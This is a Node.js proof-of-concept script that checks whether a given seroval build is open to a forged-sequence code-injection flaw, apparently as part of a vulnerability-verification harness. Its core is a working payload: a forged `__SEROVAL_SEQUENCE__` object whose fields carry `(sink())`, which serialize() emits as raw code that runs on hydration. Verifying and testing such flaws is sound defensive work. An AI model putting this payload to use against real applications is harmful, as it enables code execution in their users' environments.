// Single-target, three-state PoC for CVE-2026-116580 (seroval forged sequence).
//
// Usage: node poc_target.mjs <BUNDLE> [MARKER_FILE]
//   BUNDLE       a built seroval bundle (harness/build.mjs output)
//   MARKER_FILE  optional; written iff the attack reproduces (observable side effect)
//
// Attacks the ONE given build once. Prints exactly one of: reproduced /
// not_reproduced / inconclusive (exit 0 / 1 / 2). Diagnostics go to stderr.
//
// Primary payload: a top-level forged `__SEROVAL_SEQUENCE__` object whose `t`
// and `d` fields hold `(sink())`. On a vulnerable build, serialize() emits those
// fields as raw code; hydrating the serialized expression runs `sink()`.
import { mk, verdict, benignHealthy, hydrateExpr, classify } from "./attack_lib.mjs";

const [, , bundle, marker] = process.argv;
if (!bundle) {
  console.error("poc_target: usage: node poc_target.mjs <BUNDLE> [MARKER_FILE]");
  verdict("inconclusive", null);
}

let lib;
try {
  lib = await import(bundle);
} catch (e) {
  console.error("poc_target: cannot import bundle:", e && e.message);
  verdict("inconclusive", null);
}

if (!benignHealthy(lib)) {
  console.error("poc_target: benign health check failed (build unusable)");
  verdict("inconclusive", null);
}

let sinkCalls = 0;
const sink = () => { sinkCalls++; return 1; };
const payload = mk({ __SEROVAL_SEQUENCE__: true, v: [1], t: "(sink())", d: "(sink())" });

let expr;
try {
  expr = lib.serialize(payload);
  console.error("poc_target: serialized =", expr);
} catch (e) {
  console.error("poc_target: serialize threw:", e && e.message);
  verdict("inconclusive", marker);
}

let roundtripEqual = false;
try {
  const value = hydrateExpr(expr, sink);
  roundtripEqual = JSON.stringify(value) === JSON.stringify(payload);
} catch (e) {
  console.error("poc_target: hydrate threw:", e && e.message);
}

console.error(`poc_target: sinkCalls=${sinkCalls} roundtripEqual=${roundtripEqual}`);
verdict(classify(sinkCalls, roundtripEqual), marker);
